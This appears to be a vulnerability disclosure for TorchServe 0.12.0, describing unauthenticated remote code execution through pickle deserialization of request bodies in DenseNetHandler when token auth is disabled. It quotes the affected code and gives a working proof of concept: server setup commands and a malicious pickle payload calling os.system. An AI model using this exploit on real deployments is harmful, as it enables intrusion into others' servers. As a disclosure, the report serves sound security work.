target: https://pypi.org/project/torchserve/0.12.0/
version: 0.12.0

TorchServe 0.12.0 was discovered to deserialize the inference request body with `torch.load`
(pickle) in its built-in `DenseNetHandler`, giving remote code execution to any client that can
reach the prediction port. Token authorization must be disabled for this to be reachable:
0.12.0 enables it by default (`--disable-token-auth` turns it off, which was the default behaviour
of earlier releases and is still common in container deployments). Verified: default config returns
`400 InvalidKeyException`; with `--disable-token-auth` the same unauthenticated request executes the
pickle.

Affected code (ts/torch_handler/densenet_handler.py:99-118):

    def handle(self, data, context):
        for row in data:
            image = row.get("data") or row.get("body")
            tensor = torch.load(io.BytesIO(image))    # attacker-controlled bytes -> pickle
            values.append(tensor)

Scope notes (verified): `--handler image_classifier` maps to `ImageClassifier(VisionHandler)` and is
not affected; the vulnerable path needs the shipped `DenseNetHandler` (or a subclass). `torch.load`
with torch >= 2.6 defaults to `weights_only=True` and blocks pickle unless
`TORCH_FORCE_NO_WEIGHTS_ONLY_LOAD=1` is set; the PoC used torch 2.5.1.

POC:
```
torch-model-archiver --model-name poc --version 1.0 --model-file model.py \
  --serialized-file payload.pkl --handler handler.py --export-path model_store --force
torchserve --start --model-store model_store --models poc=poc.mar --disable-token-auth

# payload: class Evil: def __reduce__(self): return (os.system, ("id > /tmp/ts_poc",))
requests.post("http://127.0.0.1:8080/predictions/poc", data=pickle.dumps(Evil()),
              headers={"Content-Type": "application/octet-stream"})
# -> HTTP 503 (handler crashes after execution) and /tmp/ts_poc = uid=1000 ... written
```

CVE-2025-32434 concerns `torch.load` of untrusted *model files* supplied by the operator; here the
untrusted bytes come from the *request body* of the inference API.
